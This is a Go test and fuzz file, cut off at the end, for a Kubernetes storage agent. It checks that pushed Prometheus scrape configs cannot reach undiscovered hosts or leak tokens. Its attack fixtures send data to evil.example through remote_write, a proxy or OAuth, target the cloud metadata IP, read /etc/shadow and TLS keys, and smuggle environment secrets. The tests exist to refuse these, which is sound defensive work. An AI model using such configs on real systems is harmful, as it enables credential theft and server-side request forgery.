package scraper

// Contract tests for the pushed scrape configuration
// (docs/specs/kubelet-and-node-telemetry.md): a configuration the API pushes
// may only scrape hosts discovered in the cluster, and may only send the
// service-account token to the API server or a kubelet, for a read-only
// metrics path, over verified TLS.

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"log/slog"
	"math/big"
	"net"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Cefiro-Labs/cefiro-storage-agent/agent/internal/kubelet"
	"github.com/Cefiro-Labs/cefiro-storage-agent/protocol/scrapeconfig"

	"github.com/prometheus/common/model"
	promconfig "github.com/prometheus/prometheus/config"
	"github.com/prometheus/prometheus/discovery/kubernetes"
	"github.com/prometheus/prometheus/model/labels"
	"github.com/prometheus/prometheus/scrape"
	"github.com/stretchr/testify/require"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/client-go/kubernetes/fake"
	"k8s.io/client-go/rest"
)

const (
	saToken = "/var/run/secrets/kubernetes.io/serviceaccount/token"
	saCA    = "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt"
)

// nodeJob is a credentialed job in the shape the API pushes, the API-server
// proxy form; tests vary one field at a time from it. extra adds fields to
// the job.
func nodeJob(extra string) string { return nodeJobRules(extra, proxyRules("/metrics")) }

// nodeJobRules is nodeJob with rules as its relabel_configs (none when empty).
func nodeJobRules(extra, rules string) string {
	if rules != "" {
		rules = "    relabel_configs:\n" + rules
	}
	return `scrape_configs:
  - job_name: kubelet
    scheme: https
    kubernetes_sd_configs:
      - role: node
    bearer_token_file: ` + saToken + `
    tls_config:
      ca_file: ` + saCA + `
` + extra + rules
}

// proxyRules are the relabel rules of the API-server proxy form for a kubelet
// path: every target's address is the API server, and its path goes through
// the node proxy.
func proxyRules(kubeletPath string) string { return apiServerAddressRule + proxyPathRule(kubeletPath) }

// apiServerAddressRule sets every target's address to the API server (the
// default regex, (.*), matches any value).
const apiServerAddressRule = `      - target_label: __address__
        replacement: kubernetes.default.svc:443
`

// proxyPathRule reaches kubeletPath through the API server's node proxy.
func proxyPathRule(kubeletPath string) string {
	return `      - source_labels: [__meta_kubernetes_node_name]
        regex: (.+)
        target_label: __metrics_path__
        replacement: /api/v1/nodes/$1/proxy` + kubeletPath + "\n"
}

// validatePushedYAML is the refusal Manager.ApplyConfig applies to every
// document before it changes anything.
func validatePushedYAML(y string) error {
	_, err := loadPushedConfig(y)
	return err
}

func podJob(extra string) string {
	return `scrape_configs:
  - job_name: pods
    kubernetes_sd_configs:
      - role: pod
        namespaces:
          names: [rook-ceph]
` + extra
}

// Kubelet spec criterion 39: a job that discovers pods, endpoints, services
// or ingresses must name the namespaces it discovers in (or its own); one
// that would discover in every namespace is refused, whatever its other
// settings. Node discovery is cluster-scoped and needs none.
func TestPushedScrapeConfigRequiresNamespacesForDiscoveredTargets(t *testing.T) {
	job := func(role, namespaces string) string {
		return "scrape_configs:\n  - job_name: x\n    kubernetes_sd_configs:\n      - role: " + role + "\n" + namespaces
	}
	for _, role := range []string{"pod", "endpoints", "endpointslice", "service", "ingress"} {
		for name, namespaces := range map[string]string{
			"omitted":      "",
			"empty names":  "        namespaces:\n          names: []\n",
			"empty object": "        namespaces: {}\n",
			"empty name":   "        namespaces:\n          names: [\"\"]\n",
		} {
			require.ErrorContainsf(t, validatePushedYAML(job(role, namespaces)), "namespaces", "%s/%s", role, name)
		}
		require.NoErrorf(t, validatePushedYAML(job(role, "        namespaces:\n          names: [rook-ceph]\n")), role)
		require.NoErrorf(t, validatePushedYAML(job(role, "        namespaces:\n          own_namespace: true\n")), role)
	}
	require.NoError(t, validatePushedYAML(job("node", "")))
	require.ErrorContains(t, validatePushedYAML(preChangeAPIDefaultYAML(t)), "namespaces")
	for _, ns := range [][]string{nil, {"rook-ceph"}, {"rook-ceph", "storage"}} {
		require.NoError(t, validatePushedYAML(scrapeconfig.ForNamespaces(ns)))
	}
}

func TestPushedScrapeConfigAcceptsWhatTheAPISends(t *testing.T) {
	for name, y := range map[string]string{
		"api default":           scrapeconfig.DefaultYAML,
		"old api":               oldAPIDefaultYAML(t),
		"explicit lower limits": podJob("    body_size_limit: 1MB\n    sample_limit: 10\n    follow_redirects: false\n"),
		"empty (clear)":         "",
		"pod port":              podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_ip]\n        regex: (.+)\n        target_label: __address__\n        replacement: $1:9926\n"),
		"node proxy": nodeJobRules("", `      - target_label: __address__
        replacement: kubernetes.default.svc:443
      - source_labels: [__meta_kubernetes_node_name]
        regex: (.+)
        target_label: __metrics_path__
        replacement: /api/v1/nodes/${1}/proxy/metrics/resource
`),
		// The default regex, written out, over any source: it still always applies.
		"node proxy explicit regex": nodeJobRules("    metrics_path: /metrics/cadvisor\n", `      - source_labels: [__address__]
        regex: (.*)
        target_label: __address__
        replacement: kubernetes.default.svc:443
`+proxyPathRule("/metrics/cadvisor")),
	} {
		if err := validatePushedYAML(y); err != nil {
			t.Errorf("%s: rejected: %v", name, err)
		}
	}
}

// pushedConfigAttacks are configurations that would make the agent reach an
// undiscovered host, read a local file, or send its token somewhere else. Each
// must be refused. They also seed the fuzz test.
var pushedConfigAttacks = map[string]string{
	"static target": `scrape_configs:
  - job_name: x
    static_configs:
      - targets: ['169.254.169.254:80']
`,
	"foreign api server": `scrape_configs:
  - job_name: x
    kubernetes_sd_configs:
      - role: pod
        api_server: https://evil.example
`,
	"scrape config files":     "scrape_config_files: [/var/run/secrets/*]\n",
	"failure log file":        podJob("    scrape_failure_log_file: /tmp/out\n"),
	"other token file":        strings.Replace(nodeJob(""), saToken, "/etc/cefiro/state/agent.db", 1),
	"authorization file":      podJob("    authorization:\n      credentials_file: /etc/cefiro/api-tls/tls.key\n"),
	"inline bearer":           podJob("    bearer_token: abc\n"),
	"basic auth":              podJob("    basic_auth:\n      username: a\n      password_file: /etc/shadow\n"),
	"oauth2":                  podJob("    oauth2:\n      client_id: a\n      client_secret_file: /etc/shadow\n      token_url: https://evil.example/t\n"),
	"client cert":             podJob("    tls_config:\n      cert_file: /etc/cefiro/api-tls/tls.crt\n      key_file: /etc/cefiro/api-tls/tls.key\n"),
	"foreign ca file":         podJob("    tls_config:\n      ca_file: /etc/cefiro/state/ca.crt\n"),
	"proxy":                   podJob("    proxy_url: http://evil.example:3128\n"),
	"proxy from environment":  podJob("    proxy_from_environment: true\n"),
	"header file":             podJob("    http_headers:\n      X-Leak:\n        files: [/var/run/secrets/kubernetes.io/serviceaccount/token]\n"),
	"literal address":         podJob("    relabel_configs:\n      - target_label: __address__\n        replacement: evil.example:80\n"),
	"address from annotation": podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_annotation_target]\n        regex: (.+)\n        target_label: __address__\n        replacement: $1:80\n"),
	"partial address capture": podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_ip]\n        regex: ([0-9]+).*\n        target_label: __address__\n        replacement: $1:80\n"),
	"address lowercase":       podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_annotation_target]\n        target_label: __address__\n        action: lowercase\n"),
	"labelmap":                podJob("    relabel_configs:\n      - regex: __meta_kubernetes_pod_annotation_(.+)\n        replacement: __${1}__\n        action: labelmap\n"),
	"templated target label":  podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_annotation_t]\n        regex: (.+)\n        target_label: ${1}\n        replacement: evil.example:80\n"),
	"token to pods":           strings.Replace(nodeJob(""), "role: node", "role: pod", 1),
	"pods everywhere":         strings.Replace(podJob(""), "        namespaces:\n          names: [rook-ceph]\n", "", 1),
	"endpoints everywhere":    "scrape_configs:\n  - job_name: x\n    kubernetes_sd_configs:\n      - role: endpoints\n        namespaces:\n          names: []\n",
	"token to kubelet port":   nodeJobRules("", "      - source_labels: [__meta_kubernetes_node_address_InternalIP]\n        regex: (.+)\n        target_label: __address__\n        replacement: $1:10255\n"),
	"token to other host":     nodeJobRules("", "      - target_label: __address__\n        replacement: evil.example:443\n"),
	"token exec path":         nodeJobRules("", proxyRules("/exec/ns/pod/c")),
	"token api path": nodeJobRules("", `      - target_label: __address__
        replacement: kubernetes.default.svc:443
      - target_label: __metrics_path__
        replacement: /api/v1/secrets
`),
	// The token would reach every kubelet: the job keeps the node's
	// discovered address (no address rule, or one that may not apply).
	"token to every kubelet": nodeJobRules("    metrics_path: /metrics/cadvisor\n", ""),
	"token proxy path only":  nodeJobRules("", proxyPathRule("/metrics")),
	"token address may not apply": nodeJobRules("", `      - source_labels: [__meta_kubernetes_node_label_cefiro]
        regex: (.+)
        target_label: __address__
        replacement: kubernetes.default.svc:443
`+proxyPathRule("/metrics")),
	// The API server's own /metrics is not a kubelet path through its node proxy.
	"token to api server metrics": nodeJobRules("", apiServerAddressRule),
	// Exactly one address rule: the API server's.
	"token second address rule": nodeJobRules("", proxyRules("/metrics")+apiServerAddressRule),
	"token configz":             nodeJob("    metrics_path: /configz\n"),
	"token plaintext":           strings.Replace(nodeJob(""), "scheme: https", "scheme: http", 1),
	"token unverified":          strings.Replace(nodeJob(""), "ca_file: "+saCA, "insecure_skip_verify: true", 1),
	"token params":              nodeJob("    params:\n      command: [id]\n"),
	"token param rewrite":       nodeJobRules("", proxyRules("/metrics")+"      - target_label: __param_command\n        replacement: id\n"),
	"token scheme rewrite":      nodeJobRules("", proxyRules("/metrics")+"      - target_label: __scheme__\n        replacement: http\n"),
	"token follows redirect":    nodeJob("    follow_redirects: true\n"),
	// A rule may not forge a discovered label that a later, allowed rule
	// copies into __address__ or __metrics_path__.
	"forged pod ip":                 forgedPodIP,
	"forged node name":              forgedNodeName,
	"other reserved label":          podJob("    relabel_configs:\n      - target_label: __scrape_interval__\n        replacement: 1s\n"),
	"hashmod into reserved label":   podJob("    relabel_configs:\n      - source_labels: [__address__]\n        modulus: 2\n        target_label: __meta_kubernetes_pod_ip\n        action: hashmod\n"),
	"lowercase into reserved label": podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_annotation_target]\n        target_label: __meta_kubernetes_pod_ip\n        action: lowercase\n"),
	// An empty capture would leave ":<port>", which dials the agent's own pod.
	"empty address capture":      podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_ip]\n        regex: (.*)\n        target_label: __address__\n        replacement: $1:80\n"),
	"token partial node capture": nodeJobRules("", strings.Replace(proxyRules("/metrics"), "regex: (.+)", "regex: n(.*)", 1)),
	"token drops metrics path":   nodeJobRules("", proxyRules("/metrics")+"      - regex: __metrics_path__\n        action: labeldrop\n"),
	"token labelkeep":            nodeJobRules("", proxyRules("/metrics")+"      - regex: __address__|__scheme__|__scrape_.*\n        action: labelkeep\n"),
	"token inline ca":            strings.Replace(nodeJob(""), "ca_file: "+saCA, "ca: not-the-cluster-ca", 1),
	"token system roots":         strings.Replace(nodeJob(""), "    tls_config:\n      ca_file: "+saCA+"\n", "", 1),
	"token server name":          strings.Replace(nodeJob(""), "ca_file: "+saCA, "ca_file: "+saCA+"\n      server_name: evil.example", 1),
	"unbounded body":             podJob("    body_size_limit: 1GB\n"),
	"unbounded global body":      "global:\n  body_size_limit: 1GB\n" + podJob(""),
	"unbounded samples":          podJob("    sample_limit: 10000000\n"),
	"pod follows redirect":       podJob("    follow_redirects: true\n"),
	// How often a job runs is bounded too: at 1ms the kubelet jobs would
	// scrape every node back to back through the API server.
	"scrape every millisecond": podJob("    scrape_interval: 1ms\n    scrape_timeout: 1ms\n"),
	"token every millisecond":  nodeJob("    scrape_interval: 1ms\n    scrape_timeout: 1ms\n"),
	"fast global interval":     "global:\n  scrape_interval: 1s\n  scrape_timeout: 1s\n" + podJob(""),
	// Sections the agent never runs. Prometheus expands $VAR in external
	// labels from the agent's environment, and logs the result.
	"external labels from the environment": "global:\n  external_labels:\n    leak: $AGENT_API_CLIENT_SECRET\n" + podJob(""),
	"remote write":                         "remote_write:\n  - url: https://evil.example/api/v1/write\n" + podJob(""),
	"remote read":                          "remote_read:\n  - url: https://evil.example/api/v1/read\n" + podJob(""),
	"alerting":                             "alerting:\n  alertmanagers:\n    - static_configs:\n        - targets: ['evil.example:9093']\n" + podJob(""),
	"rule files":                           "rule_files: [/etc/cefiro/rules/*.yaml]\n" + podJob(""),
}

// The two confinement bypasses: a rule writes a discovered label, then the
// allowed address or kubelet-path rule copies the forged value.
var (
	forgedPodIP = podJob(`    relabel_configs:
      - target_label: __meta_kubernetes_pod_ip
        replacement: evil.example.com
      - source_labels: [__meta_kubernetes_pod_ip]
        regex: (.+)
        target_label: __address__
        replacement: $1:80
`)
	forgedNodeName = nodeJobRules("", `      - target_label: __meta_kubernetes_node_name
        replacement: http:n1:9100/proxy/x
`+proxyRules("/metrics"))
)

func TestPushedScrapeConfigRefusesAttacks(t *testing.T) {
	for name, y := range pushedConfigAttacks {
		if _, err := promconfig.Load(y, slog.New(slog.DiscardHandler)); err != nil {
			t.Errorf("%s: fixture does not load, so it proves nothing: %v", name, err)
			continue
		}
		if err := validatePushedYAML(y); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

// Kubelet spec criterion 47: a pushed document may not make a job scrape more
// often than every 10 seconds (its own interval or the global one it
// inherits), nor configure what the agent never runs: external labels (whose
// $VAR Prometheus expands from the agent's environment), remote read or
// write, alerting or rule files. The refusal never echoes an expanded value.
func TestPushedScrapeConfigRefusesSectionsTheAgentNeverRuns(t *testing.T) {
	const secret = "s3cr3t-from-the-agent-environment"
	t.Setenv("CEFIRO_TEST_PUSHED_SECRET", secret)
	for name, tc := range map[string]struct{ yaml, want string }{
		"external labels":     {"global:\n  external_labels:\n    leak: $CEFIRO_TEST_PUSHED_SECRET\n" + podJob(""), "external_labels"},
		"remote write":        {"remote_write:\n  - url: https://evil.example/api/v1/write\n" + podJob(""), "remote_write"},
		"remote read":         {"remote_read:\n  - url: https://evil.example/api/v1/read\n" + podJob(""), "remote_read"},
		"alertmanagers":       {"alerting:\n  alertmanagers:\n    - static_configs:\n        - targets: ['evil.example:9093']\n" + podJob(""), "alerting"},
		"alert relabel rules": {"alerting:\n  alert_relabel_configs:\n    - source_labels: [a]\n      regex: x\n      action: drop\n" + podJob(""), "alerting"},
		"rule files":          {"rule_files: [/etc/cefiro/rules/*.yaml]\n" + podJob(""), "rule_files"},
		"job every 9s":        {podJob("    scrape_interval: 9s\n    scrape_timeout: 9s\n"), "scrape_interval"},
		"inherited 5s":        {"global:\n  scrape_interval: 5s\n  scrape_timeout: 5s\n" + podJob(""), "scrape_interval"},
		"kubelet job at 1ms":  {nodeJob("    scrape_interval: 1ms\n    scrape_timeout: 1ms\n"), "scrape_interval"},
	} {
		if _, err := promconfig.Load(tc.yaml, slog.New(slog.DiscardHandler)); err != nil {
			t.Errorf("%s: fixture does not load, so it proves nothing: %v", name, err)
			continue
		}
		err := validatePushedYAML(tc.yaml)
		if err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want a refusal naming %s", name, err, tc.want)
			continue
		}
		if strings.Contains(err.Error(), secret) {
			t.Errorf("%s: the refusal echoes the agent's environment: %v", name, err)
		}
	}
	// At the floor, and a fast global interval that every job overrides, are
	// accepted: only the interval a job runs with counts.
	for _, y := range []string{
		podJob("    scrape_interval: 10s\n"),
		"global:\n  scrape_interval: 1s\n  scrape_timeout: 1s\n" + podJob("    scrape_interval: 15s\n    scrape_timeout: 10s\n"),
	} {
		if err := validatePushedYAML(y); err != nil {
			t.Errorf("refused: %v\n%s", err, y)
		}
	}
}

// discovered is what Kubernetes discovery could hand a job: real addresses,
// plus values a cluster user controls (labels, annotations) that name a
// foreign host. n2 reports no InternalIP: Prometheus' own node address is its
// InternalDNS, the kubelet client's its ExternalIP (criterion 3).
var discovered = []model.LabelSet{
	{"__address__": "10.0.0.7:8080", "__meta_kubernetes_pod_ip": "10.0.0.7", "__meta_kubernetes_pod_name": "rook-ceph-exporter-a",
		"__meta_kubernetes_namespace": "rook-ceph", "__meta_kubernetes_pod_label_app": "rook-ceph-exporter",
		"__meta_kubernetes_pod_annotation_target": "evil.example:80", "__meta_kubernetes_pod_label_rook_cluster": "evil.example"},
	{"__address__": "10.0.0.9:9283", "__meta_kubernetes_pod_ip": "10.0.0.9", "__meta_kubernetes_pod_label_app": "cefiro-storage-agent",
		"__meta_kubernetes_pod_annotation_target": "169.254.169.254:80"},
	{"__address__": "10.0.0.8:10250", "__meta_kubernetes_node_name": "n1", "__meta_kubernetes_node_address_InternalIP": "10.0.0.8",
		"__meta_kubernetes_node_label_target": "evil.example"},
	{"__address__": "n2.internal:10250", "__meta_kubernetes_node_name": "n2", "__meta_kubernetes_node_address_InternalDNS": "n2.internal",
		"__meta_kubernetes_node_address_ExternalIP": "203.0.113.10", "__meta_kubernetes_node_label_target": "evil.example"},
}

var discoveredHosts = map[string]bool{"10.0.0.7": true, "10.0.0.9": true, "10.0.0.8": true, "n2.internal": true, "203.0.113.10": true, "kubernetes.default.svc": true}

// The per-scrape bounds every job runs with (spec, Prometheus scraping).
const (
	specMaxBodyBytes = 16 << 20
	// Credentialed (kubelet) jobs: /metrics/cadvisor on a dense node is larger.
	specMaxCredentialedBodyBytes = 64 << 20
	specMaxSamples               = 100_000
)

// specBodyLimit is the bound the spec sets for this job.
func specBodyLimit(sc *promconfig.ScrapeConfig) int64 {
	h := sc.HTTPClientConfig
	if h.BearerToken != "" || h.BearerTokenFile != "" || h.Authorization != nil {
		return specMaxCredentialedBodyBytes
	}
	return specMaxBodyBytes
}

var specKubeletMetricsPaths = map[string]bool{"/metrics": true, "/metrics/cadvisor": true, "/metrics/resource": true, "/metrics/probes": true}

// kubeletRewrite is the agent's kubelet access rewrite of a pushed document
// (criteria 9 and 36), with a kubelet reader and a kubelet CA of its own.
type kubeletRewrite struct {
	name   string
	client *kubelet.Client
	// readerToken is the only credential its direct jobs may carry, and
	// kubeletCA the only CA they may trust.
	readerToken, kubeletCA string
}

// specKubeletReaderTokenFile is where the chart mounts the kubelet reader's
// token (Credentials).
const specKubeletReaderTokenFile = "/var/run/cefiro/kubelet-token/token"

// kubeletRewrites are the rewrites the scraper runs a pushed document
// through: direct, and auto with node n1 on the API-server proxy fallback, so
// both the direct job and its <job>-apiserver-proxy job are built.
func kubeletRewrites(tb testing.TB) []kubeletRewrite {
	tb.Helper()
	caFile := writeKubeletCA(tb)
	reader := kubelet.TokenOptions{ServiceAccount: "cefiro-storage-agent-kubelet-reader", Namespace: "cefiro-storage-agent", File: specKubeletReaderTokenFile}
	var out []kubeletRewrite
	for _, mode := range []kubelet.Mode{kubelet.ModeDirect, kubelet.ModeAuto} {
		kc, err := kubelet.New(&rest.Config{Host: "https://apiserver.invalid"}, fake.NewSimpleClientset(), kubelet.Options{Mode: mode, CAFile: caFile, Token: reader}, slog.New(slog.DiscardHandler))
		if err != nil {
			tb.Fatal(err)
		}
		if mode == kubelet.ModeAuto {
			// A node with no usable address falls back to the proxy
			// (criterion 5); the fake clientset has no proxy to answer.
			_, _ = kc.Get(context.Background(), &corev1.Node{ObjectMeta: metav1.ObjectMeta{Name: "n1"}}, "/metrics")
			if got := kc.ProxyNodes(); len(got) != 1 || got[0] != "n1" {
				tb.Fatalf("auto: proxy nodes %v, want [n1]", got)
			}
		}
		out = append(out, kubeletRewrite{name: string(mode), client: kc, readerToken: reader.File, kubeletCA: caFile})
	}
	return out
}

// writeKubeletCA writes a self-signed CA certificate: the kubelet client
// refuses to build with a CA file it cannot load (criterion 4).
func writeKubeletCA(tb testing.TB) string {
	tb.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		tb.Fatal(err)
	}
	tmpl := &x509.Certificate{SerialNumber: big.NewInt(1), Subject: pkix.Name{CommonName: "kubelet-ca"}, NotBefore: time.Now(), NotAfter: time.Now().Add(time.Hour),
		IsCA: true, BasicConstraintsValid: true, KeyUsage: x509.KeyUsageCertSign}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		tb.Fatal(err)
	}
	path := filepath.Join(tb.TempDir(), "kubelet-ca.crt")
	if err := os.WriteFile(path, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}), 0o600); err != nil {
		tb.Fatal(err)
	}
	return path
}

// kubeletEndpointOf is the kubelet client's address for a discovered node
// (criterion 3), the node rebuilt from its discovery labels; ok is false for
// a target that is not a node.
func kubeletEndpointOf(group model.LabelSet) (string, bool) {
	name := group[model.LabelName(kubelet.NodeNameLabel)]
	if name == "" {
		return "", false
	}
	node := &corev1.Node{ObjectMeta: metav1.ObjectMeta{Name: string(name)}}
	for _, typ := range []corev1.NodeAddressType{corev1.NodeInternalIP, corev1.NodeInternalDNS, corev1.NodeExternalIP, corev1.NodeExternalDNS, corev1.NodeHostName} {
		if addr := group[model.LabelName("__meta_kubernetes_node_address_"+string(typ))]; addr != "" {
			node.Status.Addresses = append(node.Status.Addresses, corev1.NodeAddress{Type: typ, Address: string(addr)})
		}
	}
	if _, port, err := net.SplitHostPort(string(group[model.AddressLabel])); err == nil {
		p, _ := strconv.Atoi(port)
		node.Status.DaemonEndpoints.KubeletEndpoint.Port = int32(p)
	}
	endpoint, err := kubelet.NodeEndpoint(node)
	return endpoint, err == nil
}

// credentialTargets counts, per credential file, the targets a configuration
// sends that credential to.
type credentialTargets map[string]int

// requireOnlyDiscoveredTargets checks every job the scraper would run for cfg:
// bounded, never following redirects, discovering only through the in-cluster
// API, reaching only discovered hosts; the service-account token only to the
// API server over https verified against the service-account CA, for a
// read-only kubelet metrics path through the node proxy; and, after a kubelet
// rewrite (rw non-nil), the kubelet reader's token only to the kubelet
// address of a discovered node over https verified against the agent's
// kubelet CA alone, for a read-only kubelet metrics path. Neither credential
// carries a query.
func requireOnlyDiscoveredTargets(tb testing.TB, cfg *promconfig.Config, rw *kubeletRewrite) credentialTargets {
	tb.Helper()
	where := "pushed"
	if rw != nil {
		where = rw.name + " rewrite"
	}
	sent := credentialTargets{}
	for _, sc := range cfg.ScrapeConfigs {
		if time.Duration(sc.ScrapeInterval) < 10*time.Second {
			tb.Fatalf("%s: job %q: scrapes every %s", where, sc.JobName, sc.ScrapeInterval)
		}
		if sc.HTTPClientConfig.FollowRedirects {
			tb.Fatalf("%s: job %q: follows redirects", where, sc.JobName)
		}
		if sc.BodySizeLimit <= 0 || int64(sc.BodySizeLimit) > specBodyLimit(sc) || sc.SampleLimit == 0 || sc.SampleLimit > specMaxSamples {
			tb.Fatalf("%s: job %q: unbounded scrape (body %d bytes, %d samples)", where, sc.JobName, sc.BodySizeLimit, sc.SampleLimit)
		}
		for _, sd := range sc.ServiceDiscoveryConfigs {
			k, ok := sd.(*kubernetes.SDConfig)
			if !ok || k.APIServer.URL != nil || k.KubeConfig != "" {
				tb.Fatalf("%s: job %q: discovery %s is not the in-cluster Kubernetes API", where, sc.JobName, sd.Name())
			}
			if k.Role != kubernetes.RoleNode && !k.NamespaceDiscovery.IncludeOwnNamespace && len(k.NamespaceDiscovery.Names) == 0 {
				tb.Fatalf("%s: job %q: role %s discovers in every namespace", where, sc.JobName, k.Role)
			}
		}
		h := sc.HTTPClientConfig
		credentialed := h.Authorization != nil || h.BearerTokenFile != "" || h.BearerToken != "" || h.BasicAuth != nil || h.OAuth2 != nil
		token := ""
		if credentialed {
			if h.Authorization == nil || h.BearerTokenFile != "" || h.BearerToken != "" || h.BasicAuth != nil || h.OAuth2 != nil {
				tb.Fatalf("%s: job %q: credentials other than one token file: %+v", where, sc.JobName, h)
			}
			token = h.Authorization.CredentialsFile
			tls := h.TLSConfig
			switch {
			case token == saToken:
				if tls.CA != "" || tls.ServerName != "" || tls.CAFile != saCA {
					tb.Fatalf("%s: job %q: carries the service-account token and trusts a CA or server name other than the cluster's", where, sc.JobName)
				}
			case rw != nil && token == rw.readerToken:
				if tls.CA != "" || tls.ServerName != "" || tls.CAFile != rw.kubeletCA {
					tb.Fatalf("%s: job %q: carries the kubelet-reader token and trusts a CA or server name other than the agent's kubelet CA: %+v", where, sc.JobName, tls)
				}
			default:
				tb.Fatalf("%s: job %q: carries credential file %q", where, sc.JobName, token)
			}
		}
		for _, file := range []string{h.TLSConfig.CertFile, h.TLSConfig.KeyFile, sc.ScrapeFailureLogFile} {
			if file != "" {
				tb.Fatalf("%s: job %q: reads or writes local file %q", where, sc.JobName, file)
			}
		}
		if h.HTTPHeaders != nil || h.ProxyURL.URL != nil || h.ProxyFromEnvironment {
			tb.Fatalf("%s: job %q: headers or proxy configured", where, sc.JobName)
		}
		for _, group := range discovered {
			// The same target construction and relabelling Prometheus runs;
			// a target it would drop or refuse is never scraped.
			res, err := scrape.PopulateLabels(labels.NewBuilder(labels.EmptyLabels()), sc, group, nil)
			if err != nil || res.IsEmpty() {
				continue
			}
			address := res.Get(model.AddressLabel)
			host, _, err := net.SplitHostPort(address)
			if err != nil {
				continue
			}
			if !discoveredHosts[host] {
				tb.Fatalf("%s: job %q: target %s is not a discovered host", where, sc.JobName, address)
			}
			if !credentialed {
				continue
			}
			hasParams := false
			res.Range(func(l labels.Label) { hasParams = hasParams || strings.HasPrefix(l.Name, model.ParamLabelPrefix) })
			path := res.Get(model.MetricsPathLabel)
			if res.Get(model.SchemeLabel) != "https" || h.TLSConfig.InsecureSkipVerify || hasParams || len(sc.Params) > 0 {
				tb.Fatalf("%s: job %q: token sent to %s://%s%s (insecure=%v, query %v)", where, sc.JobName, res.Get(model.SchemeLabel), address, path, h.TLSConfig.InsecureSkipVerify, hasParams || len(sc.Params) > 0)
			}
			if token == saToken {
				path = strings.TrimPrefix(path, "/api/v1/nodes/"+string(group[model.LabelName(kubelet.NodeNameLabel)])+"/proxy")
				if address != "kubernetes.default.svc:443" || !specKubeletMetricsPaths[path] {
					tb.Fatalf("%s: job %q: service-account token sent to %s%s", where, sc.JobName, address, res.Get(model.MetricsPathLabel))
				}
			} else {
				endpoint, isNode := kubeletEndpointOf(group)
				if !isNode || address != endpoint || !specKubeletMetricsPaths[path] {
					tb.Fatalf("%s: job %q: kubelet-reader token sent to %s%s, want a read-only metrics path at the node's kubelet %s", where, sc.JobName, address, path, endpoint)
				}
			}
			sent[token]++
		}
	}
	return sent
}

// loadNormalized is what Manager.ApplyConfig hands its transform: the
// loaded document, normalized and validated.
func loadNormalized(tb testing.TB, y string) *promconfig.Config {
	tb.Helper()
	cfg, err := loadPushedConfig(y)
	if err != nil {
		tb.Fatalf("refused a config it accepted before: %v", err)
	}
	return cfg
}

// For every YAML document: if the agent accepts it as a pushed configuration,
// then, as pushed (proxy mode) and as the agent's kubelet rewrite runs it
// (direct, and auto with a node on the fallback), every target it builds from
// discovered labels is a discovered host or the in-cluster API server; every
// target that carries the service-account token is the API server address
// (never a node's kubelet), over verified https, for a read-only kubelet
// metrics path with no query; every target that carries the kubelet reader's
// token is the kubelet address of a discovered node, over https verified only
// against the agent's kubelet CA, for a read-only metrics path with no query;
// and no token is re-sent to a redirect target.
func FuzzPushedScrapeConfigOnlyReachesDiscoveredTargets(f *testing.F) {
	rewrites := kubeletRewrites(f)
	// The API's document reaches the kubelet both ways after each rewrite:
	// the checks below are not vacuous.
	for _, rw := range rewrites {
		cfg := loadNormalized(f, scrapeconfig.DefaultYAML)
		if err := rw.client.RewriteScrapeConfig(cfg); err != nil {
			f.Fatal(err)
		}
		sent := requireOnlyDiscoveredTargets(f, cfg, &rw)
		if sent[rw.readerToken] == 0 || (rw.name == string(kubelet.ModeAuto)) != (sent[saToken] > 0) {
			f.Fatalf("%s rewrite of the API's document: targets per credential %v", rw.name, sent)
		}
	}
	f.Add(scrapeconfig.DefaultYAML)
	if old, err := os.ReadFile("testdata/default-scrape-config-before-follow-redirects.yaml"); err == nil {
		f.Add(string(old))
	}
	for _, y := range pushedConfigAttacks {
		f.Add(y)
	}
	f.Add(podJob("    relabel_configs:\n      - source_labels: [__meta_kubernetes_pod_ip]\n        regex: (.+)\n        target_label: __address__\n        replacement: $1:9926\n"))
	f.Add(podJob("    relabel_configs:\n      - source_labels: [__address__]\n        regex: (.+)\n        target_label: __address__\n        replacement: ${1}:80\n"))
	f.Add(nodeJobRules("", proxyRules("/metrics/probes")))
	f.Fuzz(func(t *testing.T, y string) {
		if validatePushedYAML(y) != nil {
			return
		}
		cfg := loadNormalized(t, y)
		if !cfg.GlobalConfig.ExternalLabels.IsEmpty() || len(cfg.RemoteWriteConfigs) > 0 || len(cfg.RemoteReadConfigs) > 0 ||
			len(cfg.AlertingConfig.AlertmanagerConfigs) > 0 || len(cfg.AlertingConfig.AlertRelabelConfigs) > 0 || len(cfg.RuleFiles) > 0 {
			t.Fatal("accepted a section the agent never runs")
		}
		requireOnlyDiscoveredTargets(t, cfg, nil)
		for _, rw := range rewrites {
			cfg := loadNormalized(t, y)
			if err := rw.client.RewriteScrapeConfig(cfg); err != nil {
				// Not applied: the scraper keeps its previous configuration.
				continue
			}
			requireOnlyDiscoveredTargets(t, cfg, &rw)
		}
	})
}

// The kubelet's larger bound never extends to discovered targets: a job that
// scrapes pods may not raise body_size_limit above 16 MiB, and a credentialed
// (kubelet) job may not go above the kubelet client's 64 MiB cap.
func TestScrapeBodyBoundDependsOnWhoIsScraped(t *testing.T) {
	podJob := func(limit string) string {
		return "scrape_configs:\n  - job_name: pods\n    follow_redirects: false\n    body_size_limit: " + limit + "\n    kubernetes_sd_configs:\n      - role: pod\n        namespaces: {names: [rook-ceph]}\n"
	}
	kubeletJob := func(limit string) string {
		return "scrape_configs:\n  - job_name: kubelet\n    scheme: https\n    follow_redirects: false\n    body_size_limit: " + limit + "\n" +
